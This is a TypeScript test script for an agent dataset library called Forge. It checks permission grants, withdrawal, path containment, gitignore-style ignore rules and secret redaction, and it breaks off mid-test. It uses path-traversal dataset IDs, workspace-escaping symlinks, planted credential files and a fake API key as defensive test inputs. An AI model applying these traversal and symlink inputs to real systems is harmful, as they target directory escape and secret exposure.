// SPDX-License-Identifier: Apache-2.0
// Copyright (c) 2026 R Digital

/**
 * Sprint 37.2.0 PR 2 of 3 Verification Gate (`AO-37B`):
 * Offline verification of `@agent-os/forge`:
 * 1. Independent revocable permission grants (`background-capture` never satisfies training/reuse/export), data-bound
 *    export/training/provider grants (dataset + manifest digest + pins), segment-aware eligibility, strict expiry, and
 *    withdrawal persisted to on-disk datasets (rows deleted, lineage flagged, digest recomputed, generations flagged)
 * 2. Pure-Node multi-source & repo dataset compiler (datasetId/path containment, gitignore-compatible `.agent-os-forgeignore`
 *    + credential denylist, Forge redaction on every field, per-split files, normalized dedup + cross-split leakage,
 *    verified loading, git history, HTML/PDF extraction, symbol-level code chunks + import neighborhoods)
 * 3. Opt-in parallel background capture queue (persisted default-OFF toggle, capture grant required, purge on disable/revoke,
 *    retention, byte cap, < 2 ms p95 enqueue, held-out exclusion, splice-on-success, out-of-process inbox drain)
 * 4. Offline Colab/Kaggle `.ipynb` exporter (recipe/baseModel injection blocked, decoded-string scanner, grant + verified
 *    dataset binding, nbformat 4.5 round trip with atomic write/read, Python compile check of every code cell)
 * 5. Managed dependency license allowlist (rejects AGPL-3.0 & unapproved LGPL-3.0 like `unsloth-zoo`) + local training supervisor (Strix Halo ROCm vs unsupported Vulkan-only zero silent cloud fallback, streaming telemetry, idempotent cancel, `memory_exhausted`)
 * (The SelfForge promotion gate is verified by verify-phase37-forge-promotion.ts.)
 */

import assert from 'node:assert/strict';
import { execFileSync, spawnSync } from 'node:child_process';
import { createHash } from 'node:crypto';
import {
  appendFileSync,
  existsSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  readdirSync,
  realpathSync,
  rmSync,
  symlinkSync,
  writeFileSync,
} from 'node:fs';
import { tmpdir } from 'node:os';
import { join, resolve as resolvePath } from 'node:path';
import { deflateSync } from 'node:zlib';
import { detectHardwareProfile } from '@agent-os/providers';
import {
  FORGE_DATASET_INTEGRITY_CODE,
  FORGE_DATASET_UNVERIFIABLE_CODE,
  FORGE_DISALLOWED_DEPENDENCY_LICENSE_CODE,
  FORGE_EXPORT_PERMISSION_REQUIRED_CODE,
  FORGE_INVALID_DATASET_ID_CODE,
  FORGE_INVALID_GRANT_CODE,
  FORGE_INVALID_NOTEBOOK_INPUT_CODE,
  FORGE_INVALID_RETENTION_CODE,
  FORGE_MANIFEST_DIGEST_MISMATCH_CODE,
  FORGE_NOTEBOOK_NOT_FOUND_CODE,
  FORGE_NOTEBOOK_POLICY_VIOLATION_CODE,
  FORGE_NOTEBOOK_RECIPES,
  FORGE_NOTEBOOK_REFUSED_GRPO_VERIFIERS,
  FORGE_PATH_TRAVERSAL_CODE,
  FORGE_PERMISSION_DENIED_CODE,
  FORGE_SPLIT_LEAKAGE_CODE,
  FORGE_TRAINING_GRANT_REQUIRED_CODE,
  FORGE_UNKNOWN_VERIFIER_CODE,
  FORGE_UNSUPPORTED_BACKEND_CODE,
  ForgeBackgroundCaptureQueue,
  ForgeError,
  ForgeIgnoreMatcher,
  ForgePermissionStore,
  ForgeTrainingSupervisor,
  appendCaptureInboxEvent,
  assertSplitDisjoint,
  assertValidDatasetId,
  chunkSourceCode,
  compileForgeDataset,
  computeDatasetManifestDigest,
  createMoESafeTrainingPreset,
  detectForgeSecrets,
  extractPdfText,
  forgeRedactText,
  generateForgeNotebook,
  htmlToText,
  isForgeDeniedPath,
  loadVerifiedForgeDataset,
  normalizeWorkspaceKey,
  planAdapterMergeAndQuantize,
  readForgeCaptureState,
  readForgeNotebook,
  resolveForgeDatasetDir,
  scanNotebookArtifact,
  sourceMatchesPattern,
  validateNotebookStructure,
  verifyResolvedDependencyLicenses,
  workspacesEqual,
  writeForgeNotebook,
  type ForgeCaptureEvent,
  type ForgeCaptureEventKind,
  type ForgeDatasetManifest,
} from '@agent-os/forge';

let passed = 0;
let failed = 0;

async function check(name: string, fn: () => Promise<void> | void): Promise<void> {
  try {
    await fn();
    passed++;
    console.log(`  ✓ ${name}`);
  } catch (err) {
    failed++;
    console.error(`  ✗ ${name}`);
    console.error('   ', err instanceof Error ? err.stack : err);
  }
}

const DIGEST_A = 'a'.repeat(64);
const DIGEST_B = 'b'.repeat(64);

function expectForgeError(fn: () => unknown, code: string): void {
  assert.throws(fn, (err: unknown) => {
    if (err instanceof ForgeError && err.code === code) return true;
    throw new Error(`expected ForgeError ${code}, got ${err instanceof ForgeError ? err.code : String(err)}`);
  });
}

/** Builds a minimal one-page PDF whose content stream is Flate-compressed. */
function makePdf(content: string): Buffer {
  const stream = deflateSync(Buffer.from(content, 'latin1'));
  const objs = [
    '<< /Type /Catalog /Pages 2 0 R >>',
    '<< /Type /Pages /Kids [3 0 R] /Count 1 >>',
    '<< /Type /Page /Parent 2 0 R /Contents 4 0 R /MediaBox [0 0 612 792] >>',
  ];
  const parts: Buffer[] = [Buffer.from('%PDF-1.4\n', 'latin1')];
  const offsets: number[] = [];
  let len = parts[0]!.length;
  objs.forEach((o, i) => {
    offsets.push(len);
    const b = Buffer.from(`${i + 1} 0 obj\n${o}\nendobj\n`, 'latin1');
    parts.push(b);
    len += b.length;
  });
  offsets.push(len);
  const head = Buffer.from(`4 0 obj\n<< /Length ${stream.length} /Filter /FlateDecode >>\nstream\n`, 'latin1');
  const tailBuf = Buffer.from('\nendstream\nendobj\n', 'latin1');
  parts.push(head, stream, tailBuf);
  len += head.length + stream.length + tailBuf.length;
  const xref = `xref\n0 5\n0000000000 65535 f \n${offsets.map((o) => `${String(o).padStart(10, '0')} 00000 n \n`).join('')}trailer\n<< /Size 5 /Root 1 0 R >>\nstartxref\n${len}\n%%EOF\n`;
  parts.push(Buffer.from(xref, 'latin1'));
  return Buffer.concat(parts);
}

let pythonAvailable: boolean | undefined;

/** Compiles (never executes) every code cell with python3 when available. IPython `!` lines become `pass`. */
function pythonCompileCells(notebookJson: string): void {
  if (pythonAvailable === undefined) {
    pythonAvailable = spawnSync('python3', ['--version'], { encoding: 'utf8' }).status === 0;
    if (!pythonAvailable) console.log('    (python3 not available: skipping Python compile() of notebook code cells)');
  }
  if (!pythonAvailable) return;
  const nb = JSON.parse(notebookJson) as { cells: Array<{ cell_type: string; source: string[] }> };
  const cells = nb.cells
    .filter((c) => c.cell_type === 'code')
    .map((c) => c.source.join('').split('\n').map((l) => (/^\s*!/.test(l) ? l.replace(/!.*/, 'pass') : l)).join('\n'));
  const script = 'import sys, json\ncells = json.load(sys.stdin)\nfor i, src in enumerate(cells):\n    compile(src, "cell" + str(i), "exec")\nprint("compiled", len(cells))\n';
  const res = spawnSync('python3', ['-I', '-c', script], { input: JSON.stringify(cells), encoding: 'utf8' });
  assert.equal(res.status, 0, `python3 compile() failed: ${res.stderr}`);
  assert.match(res.stdout, /compiled \d+/);
}

/**
 * Executes a generated notebook's code cells offline with python3 (IPython `!pip` lines become
 * `pass`; nothing is installed). `afterSamples` runs right after the SAMPLES cell (to swap in other
 * rows), `epilogue` after the last cell; `runTraining` flips `RUN_TRAINING`. Returns null without python3.
 */
function pythonRunNotebook(
  notebookJson: string,
  opts: { runTraining?: boolean; afterSamples?: string; epilogue?: string } = {},
): { status: number | null; stdout: string; stderr: string } | null {
  if (pythonAvailable === undefined) pythonAvailable = spawnSync('python3', ['--version'], { encoding: 'utf8' }).status === 0;
  if (!pythonAvailable) return null;
  const nb = JSON.parse(notebookJson) as { cells: Array<{ cell_type: string; source: string[] }> };
  const cells = nb.cells
    .filter((c) => c.cell_type === 'code')
    .map((c) => c.source.join('').split('\n').map((l) => (/^\s*!/.test(l) ? l.replace(/!.*/, 'pass') : l)).join('\n'));
  const parts: string[] = [];
  for (const cell of cells) {
    parts.push(opts.runTraining ? cell.replace(/^RUN_TRAINING = False$/m, 'RUN_TRAINING = True') : cell);
    if (opts.afterSamples && /^SAMPLES = json\.loads\(/m.test(cell)) parts.push(opts.afterSamples);
  }
  if (opts.epilogue) parts.push(opts.epilogue);
  parts.push('import sys\nassert not any(m in sys.modules for m in ("torch", "transformers", "trl", "peft", "datasets")), "dry run imported a training library"\n');
  const res = spawnSync('python3', ['-I', '-'], { input: parts.join('\n\n'), encoding: 'utf8', timeout: 60_000 });
  return { status: res.status, stdout: res.stdout, stderr: res.stderr };
}

async function main(): Promise<void> {
  console.log('verify-phase37-forge-core — Sprint 37.2.0 PR 2 of 3 verification\n');
  const scratch = mkdtempSync(join(tmpdir(), 'agent-os-forge-core-'));

  try {
    // -----------------------------------------------------------------------
    // Permissions & lineage
    // -----------------------------------------------------------------------
    await check('Permissions enforce exact purpose isolation (capture grants nothing else), split disjointness, and in-memory withdrawal propagation', () => {
      const ws = join(scratch, 'ws-perm');
      mkdirSync(ws, { recursive: true });
      const store = new ForgePermissionStore(join(scratch, 'perms.json'));

      const capGrant = store.issueGrant({
        workspaceDir: ws,
        purpose: 'background-capture',
        ownerPrincipal: 'owner:local',
        eligibleSources: ['src/'],
      });
      assert.equal(store.checkGrant({ grantId: capGrant.grantId, workspaceDir: ws, purpose: 'background-capture', sourceId: 'src/a.ts' }).allowed, true);
      for (const other of ['local-training', 'provider-reuse', 'notebook-export'] as const) {
        const res = store.checkGrant({ grantId: capGrant.grantId, workspaceDir: ws, purpose: other, datasetId: 'ds1', manifestDigest: DIGEST_A });
        assert.equal(res.allowed, false);
        assert.equal(res.code, FORGE_PERMISSION_DENIED_CODE);
      }

      assert.throws(
        () => assertSplitDisjoint(['h1', 'h2'], ['h2', 'h3']),
        (err: unknown) => err instanceof ForgeError && err.code === FORGE_SPLIT_LEAKAGE_CODE,
      );

      const rows = [
        {
          rowId: 'r1',
          sourceId: 'src/a.ts',
          sourceType: 'repo-file' as const,
          sourceRevision: 'HEAD',
          workspaceDir: ws,
          permittedUses: ['local-training' as const],
          policyRevision: 'v1',
          split: 'train' as const,
          contentSha256: 'aa',
          transformations: ['chatml'],
          grantId: capGrant.grantId,
        },
      ];
      const pendingJobs = [{ jobId: 'j1', grantId: capGrant.grantId, status: 'queued' }];
      const generations = [{ generationId: 'g1', sourceIds: ['src/a.ts'] }];
      const report = store.withdrawByGrantOrSource({
        grantId: capGrant.grantId,
        sourceId: 'src/a.ts',
        reason: 'owner_withdrew',
        targets: { rows, pendingJobs, generations },
      });
      assert.equal(report.withdrawnRows, 1);
      assert.equal(report.flaggedJobs, 1);
      assert.equal(report.flaggedGenerations, 1);
      assert.equal(pendingJobs[0]!.status, 'review_required');
      assert.equal(store.checkGrant({ grantId: capGrant.grantId, workspaceDir: ws, purpose: 'background-capture' }).allowed, false);
    });

    await check('Export/training/provider grants are data-bound: datasetId+manifestDigest required at issue and at check; baseModel/recipe/provider/destination pins enforced (A-vs-B)', () => {
      const ws = join(scratch, 'ws-bind');
      mkdirSync(ws, { recursive: true });
      const store = new ForgePermissionStore();
      for (const purpose of ['notebook-export', 'local-training', 'provider-reuse'] as const) {
        expectForgeError(() => store.issueGrant({ workspaceDir: ws, purpose, ownerPrincipal: 'o', eligibleSources: ['*'] }), FORGE_INVALID_GRANT_CODE);
        expectForgeError(() => store.issueGrant({ workspaceDir: ws, purpose, ownerPrincipal: 'o', eligibleSources: ['*'], manifestDigest: DIGEST_A }), FORGE_INVALID_GRANT_CODE);
        expectForgeError(() => store.issueGrant({ workspaceDir: ws, purpose, ownerPrincipal: 'o', eligibleSources: ['*'], datasetId: 'dsA' }), FORGE_INVALID_GRANT_CODE);
        expectForgeError(() => store.issueGrant({ workspaceDir: ws, purpose, ownerPrincipal: 'o', eligibleSources: ['*'], datasetId: '../x', manifestDigest: DIGEST_A }), FORGE_INVALID_DATASET_ID_CODE);
        expectForgeError(() => store.issueGrant({ workspaceDir: ws, purpose, ownerPrincipal: 'o', eligibleSources: ['*'], datasetId: 'dsA', manifestDigest: 'not-hex' }), FORGE_INVALID_GRANT_CODE);
      }
      const g = store.issueGrant({
        workspaceDir: ws,
        purpose: 'notebook-export',
        ownerPrincipal: 'o',
        eligibleSources: ['*'],
        datasetId: 'dsA',
        manifestDigest: DIGEST_A,
        destination: 'colab',
        baseModel: 'Qwen/Qwen3-8B',
        recipe: 'sft-qlora',
      });
      const ok = { grantId: g.grantId, workspaceDir: ws, purpose: 'notebook-export' as const, datasetId: 'dsA', manifestDigest: DIGEST_A, destination: 'colab', baseModel: 'Qwen/Qwen3-8B', recipe: 'sft-qlora' };
      assert.equal(store.checkGrant(ok).allowed, true);
      // Dataset B with digest A (old fail-open) and omitted bindings are all denied.
      assert.equal(store.checkGrant({ ...ok, datasetId: 'dsB' }).allowed, false);
      assert.equal(store.checkGrant({ ...ok, manifestDigest: DIGEST_B }).allowed, false);
      const { datasetId: _d, ...noDataset } = ok;
      assert.equal(store.checkGrant(noDataset).allowed, false);
      const { manifestDigest: _m, ...noDigest } = ok;
      assert.equal(store.checkGrant(noDigest).allowed, false);
      const { baseModel: _b, ...noModel } = ok;
      assert.equal(store.checkGrant(noModel).allowed, false);
      assert.equal(store.checkGrant({ ...ok, baseModel: 'other/model' }).allowed, false);
      assert.equal(store.checkGrant({ ...ok, recipe: 'dpo-lora' }).allowed, false);
      const { destination: _t, ...noDest } = ok;
      assert.equal(store.checkGrant(noDest).allowed, false);
      assert.equal(store.checkGrant({ ...ok, destination: 'kaggle' }).allowed, false);

      const p = store.issueGrant({ workspaceDir: ws, purpose: 'provider-reuse', ownerPrincipal: 'o', eligibleSources: ['*'], datasetId: 'dsA', manifestDigest: DIGEST_A, providerId: 'p1' });
      assert.equal(store.checkGrant({ grantId: p.grantId, workspaceDir: ws, purpose: 'provider-reuse', datasetId: 'dsA', manifestDigest: DIGEST_A, providerId: 'p1' }).allowed, true);
      assert.equal(store.checkGrant({ grantId: p.grantId, workspaceDir: ws, purpose: 'provider-reuse', datasetId: 'dsA', manifestDigest: DIGEST_A }).allowed, false);
      assert.equal(store.checkGrant({ grantId: p.grantId, workspaceDir: ws, purpose: 'provider-reuse', datasetId: 'dsA', manifestDigest: DIGEST_A, providerId: 'p2' }).allowed, false);
    });

    await check('Missing or unreadable stored grants cannot authorize work from cache', () => {
      const file = join(scratch, 'live-grants.json');
      const store = new ForgePermissionStore(file);
      const request = { workspaceDir: scratch, purpose: 'background-capture' as const };
      const grant = store.issueGrant({ ...request, ownerPrincipal: 'owner', eligibleSources: ['*'] });
      const check = () => store.checkGrant({ ...request, grantId: grant.grantId }).allowed;
      assert.equal(check(), true);
      const saved = readFileSync(file);
      writeFileSync(file, '{');
      assert.equal(check(), false);
      assert.equal(store.findActiveGrant(scratch, request.purpose), null);
      assert.equal(store.getGrant(grant.grantId), null);
      assert.throws(() => store.issueGrant({ ...request, ownerPrincipal: 'owner', eligibleSources: ['*'] }));
      assert.equal(readFileSync(file, 'utf8'), '{');
      rmSync(file);
      assert.equal(check(), false);
      writeFileSync(file, saved);
      assert.equal(check(), true);
    });

    await check('Grant source eligibility: empty list allows nothing, segment-aware prefixes, explicit wildcard; invalid TTL/expiry throws; stored NaN expiry denies; workspace case per platform', () => {
      const ws = join(scratch, 'ws-elig');
      mkdirSync(ws, { recursive: true });
      const store = new ForgePermissionStore();
      const empty = store.issueGrant({ workspaceDir: ws, purpose: 'background-capture', ownerPrincipal: 'o', eligibleSources: [] });
      assert.equal(store.checkGrant({ grantId: empty.grantId, workspaceDir: ws, purpose: 'background-capture', sourceId: 'anything' }).allowed, false);
      const seg = store.issueGrant({ workspaceDir: ws, purpose: 'background-capture', ownerPrincipal: 'o', eligibleSources: ['src'] });
      const chk = (sourceId: string) => store.checkGrant({ grantId: seg.grantId, workspaceDir: ws, purpose: 'background-capture', sourceId }).allowed;
      assert.equal(chk('src'), true);
      assert.equal(chk('src/a.ts'), true);
      assert.equal(chk('src-private/x'), false);
      assert.equal(chk('srcx'), false);
      assert.equal(chk('lib/src/a.ts'), false);
      assert.equal(sourceMatchesPattern('docs/a.md', '*'), true);
      assert.equal(sourceMatchesPattern('src\\a.ts', 'src/'), true);

      for (const ttlMs of [Number.NaN, -1, 0, Number.POSITIVE_INFINITY, 400 * 24 * 3600 * 1000]) {
        expectForgeError(() => store.issueGrant({ workspaceDir: ws, purpose: 'background-capture', ownerPrincipal: 'o', eligibleSources: ['*'], ttlMs }), FORGE_INVALID_GRANT_CODE);
      }
      for (const expiresAt of ['garbage', '1999-01-01T00:00:00Z']) {
        expectForgeError(() => store.issueGrant({ workspaceDir: ws, purpose: 'background-capture', ownerPrincipal: 'o', eligibleSources: ['*'], expiresAt }), FORGE_INVALID_GRANT_CODE);
      }
      expectForgeError(
        () => store.issueGrant({ workspaceDir: ws, purpose: 'background-capture', ownerPrincipal: 'o', eligibleSources: undefined as unknown as string[] }),
        FORGE_INVALID_GRANT_CODE,
      );

      const stateFile = join(scratch, 'perms-nan.json');
      writeFileSync(
        stateFile,
        JSON.stringify({
          grants: [{ grantId: 'fg_nan', workspaceDir: ws, purpose: 'background-capture', ownerPrincipal: 'o', eligibleSources: ['*'], issuedAt: new Date().toISOString(), expiresAt: 'NaN' }],
        }),
      );
      assert.equal(new ForgePermissionStore(stateFile).checkGrant({ grantId: 'fg_nan', workspaceDir: ws, purpose: 'background-capture' }).allowed, false);

      // normalizeWorkspaceKey resolves against the host (a drive letter is prepended on a Windows host);
      // only the case folding follows the simulated platform.
      const hostResolved = resolvePath('/Repo/Ws/').replace(/\\/g, '/');
      assert.equal(normalizeWorkspaceKey('/Repo/Ws/', 'darwin'), hostResolved.toLowerCase());
      assert.equal(normalizeWorkspaceKey('/Repo/Ws/', 'linux'), hostResolved);
      if (process.platform !== 'win32') {
        assert.equal(normalizeWorkspaceKey('/Repo/Ws/', 'darwin'), '/repo/ws');
        assert.equal(normalizeWorkspaceKey('/Repo/Ws/', 'linux'), '/Repo/Ws');
      }
      assert.equal(workspacesEqual('/Repo/Ws', '/repo/ws', 'linux'), false);
      assert.equal(workspacesEqual('/Repo/Ws', '/repo/ws/', 'win32'), true);
      assert.equal(store.checkGrant({ grantId: seg.grantId, workspaceDir: `${ws}/`, purpose: 'background-capture', sourceId: 'src/a' }).allowed, true);
      if (process.platform === 'linux') {
        assert.equal(store.checkGrant({ grantId: seg.grantId, workspaceDir: ws.toUpperCase(), purpose: 'background-capture', sourceId: 'src/a' }).allowed, false);
      }
    });

    await check('Withdrawal persists to disk: rows deleted from row files, lineage flagged with reason, manifest re-digested + reviewRequired, affected datasets reported and generations flagged', () => {
      const ws = join(scratch, 'ws-withdraw');
      mkdirSync(ws, { recursive: true });
      const store = new ForgePermissionStore();
      const ingest = store.issueGrant({ workspaceDir: ws, purpose: 'background-capture', ownerPrincipal: 'o', eligibleSources: ['*'] });
      const compiled = compileForgeDataset({
        workspaceDir: ws,
        datasetId: 'ds_wd',
        formats: ['sft'],
        grantId: ingest.grantId,
        documents: [
          { sourceId: 'src/a.md', sourceType: 'doc', title: 'A', content: 'WITHDRAW_ME alpha', split: 'train' },
          { sourceId: 'src-private/b.md', sourceType: 'doc', title: 'B', content: 'KEEP_ME beta', split: 'train' },
          { sourceId: 'docs/c.md', sourceType: 'doc', title: 'C', content: 'KEEP_ME gamma', split: 'train' },
        ],
      });
      assert.ok(compiled.manifest.lineage.every((r) => r.grantId === ingest.grantId && typeof r.expiresAt === 'string'));
      const oldDigest = compiled.manifest.manifestDigest;
      const generations: Array<{ generationId: string; datasetIds: string[]; flaggedForReview?: boolean }> = [
        { generationId: 'gen_x', datasetIds: ['ds_wd'] },
      ];
      const pendingJobs = [{ jobId: 'job_x', datasetId: 'ds_wd', status: 'queued' }];
      const report = store.withdrawByGrantOrSource({ sourceId: 'src', workspaceDir: ws, reason: 'owner_withdrew_src', targets: { generations, pendingJobs } });
      assert.deepEqual(report.affectedDatasetIds, ['ds_wd']);
      assert.equal(report.persistedWithdrawnRows, 1);
      assert.equal(generations[0]!.flaggedForReview, true);
      assert.equal(pendingJobs[0]!.status, 'review_required');
      const trainText = readFileSync(compiled.splitFiles.sft!.train, 'utf8');
      assert.equal(trainText.includes('WITHDRAW_ME'), false);
      assert.equal(trainText.includes('KEEP_ME beta'), true, 'segment-aware: src-private must survive a src withdrawal');
      const manifest = JSON.parse(readFileSync(compiled.manifestPath, 'utf8')) as ForgeDatasetManifest;
      const row = manifest.lineage.find((r) => r.sourceId === 'src/a.md')!;
      assert.equal(row.withdrawn, true);
      assert.equal(row.withdrawalReason, 'owner_withdrew_src');
      assert.equal(manifest.reviewRequired, true);
      assert.equal(manifest.withdrawals?.length, 1);
      assert.notEqual(manifest.manifestDigest, oldDigest);
      assert.equal(computeDatasetManifestDigest(manifest), manifest.manifestDigest);
      expectForgeError(
        () => loadVerifiedForgeDataset({ workspaceDir: ws, datasetId: 'ds_wd', manifestDigest: oldDigest, split: 'train' }),
        FORGE_MANIFEST_DIGEST_MISMATCH_CODE,
      );
      const reloaded = loadVerifiedForgeDataset({ workspaceDir: ws, datasetId: 'ds_wd', manifestDigest: manifest.manifestDigest, split: 'train' });
      assert.equal(reloaded.rows.length, 2);

      // Withdrawal by grant persists too.
      const byGrant = store.withdrawByGrantOrSource({ grantId: ingest.grantId, reason: 'grant_withdrawn' });
      assert.deepEqual(byGrant.affectedDatasetIds, ['ds_wd']);
      assert.equal(byGrant.persistedWithdrawnRows, 2);
      assert.equal(readFileSync(compiled.splitFiles.sft!.train, 'utf8'), '');
    });

    // -----------------------------------------------------------------------
    // Dataset storage & paths
    // -----------------------------------------------------------------------
    await check('datasetId traversal is refused everywhere a datasetId touches the filesystem; symlinked .agent-os / forge / dataset dirs escaping the workspace are refused', () => {
      const base = join(scratch, 'trav');
      const ws = join(base, 'repo');
      mkdirSync(join(ws, 'src'), { recursive: true });
      for (const bad of ['../../../src', '../../../../outside', 'a/b', '.hidden', 'a..b', '', 'x'.repeat(65), 'C:evil', 'ok\0']) {
        expectForgeError(
          () => compileForgeDataset({ workspaceDir: ws, datasetId: bad, formats: ['sft'], documents: [{ sourceId: 'd', sourceType: 'doc', title: 't', content: 'c' }] }),
          FORGE_INVALID_DATASET_ID_CODE,
        );
      }
      assert.deepEqual(readdirSync(join(ws, 'src')), []);
      assert.equal(existsSync(join(base, 'outside')), false);
      assert.equal(existsSync(join(ws, '.agent-os')), false, 'nothing may be written before validation passes');
      assert.doesNotThrow(() => assertValidDatasetId('ds_ok-1.v2'));
      expectForgeError(() => loadVerifiedForgeDataset({ workspaceDir: ws, datasetId: '../x', manifestDigest: DIGEST_A, split: 'train' }), FORGE_INVALID_DATASET_ID_CODE);
      expectForgeError(() => resolveForgeDatasetDir(ws, '..'), FORGE_INVALID_DATASET_ID_CODE);

      // .agent-os symlink escaping the workspace
      const outside = join(base, 'outside-target');
      mkdirSync(outside, { recursive: true });
      const ws2 = join(base, 'repo2');
      mkdirSync(ws2, { recursive: true });
      symlinkSync(outside, join(ws2, '.agent-os'), 'dir');
      expectForgeError(() => compileForgeDataset({ workspaceDir: ws2, datasetId: 'dsx', formats: ['sft'] }), FORGE_PATH_TRAVERSAL_CODE);
      assert.deepEqual(readdirSync(outside), []);
      // .agent-os/forge symlink escaping
      const ws3 = join(base, 'repo3');
      mkdirSync(join(ws3, '.agent-os'), { recursive: true });
      symlinkSync(outside, join(ws3, '.agent-os', 'forge'), 'dir');
      expectForgeError(() => compileForgeDataset({ workspaceDir: ws3, datasetId: 'dsx', formats: ['sft'] }), FORGE_PATH_TRAVERSAL_CODE);
      assert.deepEqual(readdirSync(outside), []);
      // Planted datasets/<id> symlink escaping
      const ws4 = join(base, 'repo4');
      mkdirSync(join(ws4, '.agent-os', 'forge', 'datasets'), { recursive: true });
      symlinkSync(outside, join(ws4, '.agent-os', 'forge', 'datasets', 'dsx'), 'dir');
      expectForgeError(() => compileForgeDataset({ workspaceDir: ws4, datasetId: 'dsx', formats: ['sft'] }), FORGE_PATH_TRAVERSAL_CODE);
      assert.deepEqual(readdirSync(outside), []);
    });

    await check('Repo compiler: gitignore-compatible forgeignore (globs, anchoring, negation, dir-only) checked before reading, credential denylist, symlink/binary/oversize skipped and recorded', () => {
      const ws = join(scratch, 'ws-repo');
      mkdirSync(join(ws, 'src', 'nested'), { recursive: true });
      mkdirSync(join(ws, 'config', 'sub'), { recursive: true });
      mkdirSync(join(ws, 'private'), { recursive: true });
      mkdirSync(join(ws, 'docs', 'private'), { recursive: true });
      mkdirSync(join(ws, 'logs'), { recursive: true });
      writeFileSync(join(ws, '.agent-os-forgeignore'), '# comment\nconfig/*.secret.json\n/private\n*.md\n!KEEP.md\nlogs/\n!logs/keep.txt\n', 'utf8');
      writeFileSync(join(ws, 'config', 'prod.secret.json'), '{"x":"CONFIG_GLOB_LEAK"}');
      writeFileSync(join(ws, 'config', 'sub', 'deep.secret.json'), '{"x":"DEEP_NOT_ANCHORED_MATCH_OK"}');
      writeFileSync(join(ws, 'private', 'notes.txt'), 'ANCHORED_LEAK');
      writeFileSync(join(ws, 'docs', 'private', 'inner.txt'), 'NON_ROOT_PRIVATE_INCLUDED');
      writeFileSync(join(ws, 'notes.md'), 'MD_LEAK');
      writeFileSync(join(ws, 'KEEP.md'), 'NEGATED_KEEP_INCLUDED');
      writeFileSync(join(ws, 'logs', 'keep.txt'), 'LOG_DIR_LEAK');
      writeFileSync(join(ws, '.env.local'), 'ENV_FILE_LEAK=1');
      writeFileSync(join(ws, 'credentials.json'), '{"password":"CRED_FILE_LEAK"}');
      writeFileSync(join(ws, 'service-account-prod.json'), '{"k":"SA_LEAK"}');
      writeFileSync(join(ws, 'id_rsa'), 'RSA_LEAK');
      writeFileSync(join(ws, 'prod.tfvars'), 'TFVARS_LEAK');
      writeFileSync(join(ws, 'src', 'index.ts'), 'export const apiKey = "sk-1234567890abcdefghijklmnop123456";\n', 'utf8');
      writeFileSync(join(ws, 'src', 'bin.ts'), Buffer.from([0x65, 0x78, 0x00, 0x01, 0x02, 0x70]));
      writeFileSync(join(ws, 'src', 'big.ts'), `export const big = "${'x'.repeat(70 * 1024)}";\n`);
      symlinkSync(join(ws, 'src', 'index.ts'), join(ws, 'src', 'link.ts'));
      symlinkSync(join(scratch), join(ws, 'src', 'outside-link'), 'dir');
      symlinkSync(join(ws, 'src', 'index.ts'), join(ws, 'logs', 'ignored-link.ts'));

      const compiled = compileForgeDataset({ workspaceDir: ws, datasetId: 'ds_repo', formats: ['sft'], includeRepoFiles: true });
      const all = Object.values(compiled.splitFiles.sft!).map((p) => readFileSync(p, 'utf8')).join('\n');
      for (const leak of ['CONFIG_GLOB_LEAK', 'ANCHORED_LEAK', 'MD_LEAK', 'LOG_DIR_LEAK', 'ENV_FILE_LEAK', 'CRED_FILE_LEAK', 'SA_LEAK', 'RSA_LEAK', 'TFVARS_LEAK', 'sk-1234567890abcdefghijklmnop123456']) {
        assert.equal(all.includes(leak), false, `leaked ${leak}`);
      }
      assert.equal(all.includes('NEGATED_KEEP_INCLUDED'), true, '!KEEP.md negation must re-include');
      assert.equal(all.includes('DEEP_NOT_ANCHORED_MATCH_OK'), true, 'config/*.secret.json is anchored to one level');
      assert.equal(all.includes('NON_ROOT_PRIVATE_INCLUDED'), true, '/private only anchors at the root');
      const skipped = compiled.manifest.skipped ?? [];
      assert.ok(skipped.some((s) => s.sourceId === 'src/link.ts' && s.reason === 'symlink'));
      assert.ok(skipped.some((s) => s.sourceId === 'src/outside-link' && s.reason === 'symlink'));
      assert.ok(skipped.some((s) => s.sourceId === 'src/bin.ts' && s.reason === 'binary'));
      assert.ok(skipped.some((s) => s.sourceId === 'src/big.ts' && s.reason === 'too_large'));
      assert.equal(skipped.some((s) => s.sourceId.startsWith('logs/')), false, 'ignored paths are never opened or stat-ed');
      assert.equal(existsSync(join(ws, '.agent-os', 'forge', '.gitignore')), true);
      assert.ok(compiled.manifest.lineage.some((r) => r.transformations.includes('redact-secrets')));
    });

    await check('ForgeIgnoreMatcher implements gitignore semantics (*, **, ?, classes, anchoring, dir-only, last-match negation, escapes, case rules) and the non-negatable denylist', () => {
      const m = new ForgeIgnoreMatcher(
        [
          '# comment',
          '',
          '*.log',
          '!important.log',
          'build/',
          '/root-only.txt',
          'docs/**/*.draft',
          '**/cache',
          'a/**/z.txt',
          'file?.txt',
          'data[0-9].csv',
          'tmp[!a].bin',
          '\\#literal',
          '\\!bang',
          'spaced\\ ',
          'trailing.txt   ',
          'vendor/',
          '!vendor/keep.js',
          '!.env',
        ].join('\n'),
        { caseInsensitive: false, includeDefaults: false },
      );
      const t = (p: string, dir = false) => m.isIgnored(p, dir);
      assert.equal(t('x.log'), true);
      assert.equal(t('deep/x.log'), true);
      assert.equal(t('important.log'), false);
      assert.equal(t('build', true), true);
      assert.equal(t('build'), false, 'dir-only pattern must not match a file');
      assert.equal(t('src/build/out.js'), true);
      assert.equal(t('root-only.txt'), true);
      assert.equal(t('sub/root-only.txt'), false);
      assert.equal(t('docs/a/b/c.draft'), true);
      assert.equal(t('docs/c.draft'), true);
      assert.equal(t('other/c.draft'), false);
      assert.equal(t('x/y/cache/file'), true);
      assert.equal(t('a/z.txt'), true);
      assert.equal(t('a/b/c/z.txt'), true);
      assert.equal(t('file1.txt'), true);
      assert.equal(t('file12.txt'), false);
      assert.equal(t('data7.csv'), true);
      assert.equal(t('datax.csv'), false);
      assert.equal(t('tmpb.bin'), true);
      assert.equal(t('tmpa.bin'), false);
      assert.equal(t('#literal'), true);
      assert.equal(t('!bang'), true);
      assert.equal(t('spaced '), true);
      assert.equal(t('trailing.txt'), true);
      assert.equal(t('vendor/keep.js'), true, 'a negation cannot re-include a file inside an ignored directory');
      assert.equal(t('.env'), true, 'denylist cannot be negated');
      assert.equal(t('X.LOG'), false, 'case-sensitive by default on Linux');
      const ci = new ForgeIgnoreMatcher('*.md\n/Private\n', { caseInsensitive: true, includeDefaults: false });
      assert.equal(ci.isIgnored('Secret-Plan.MD'), true);
      assert.equal(ci.isIgnored('private/x.txt'), true);
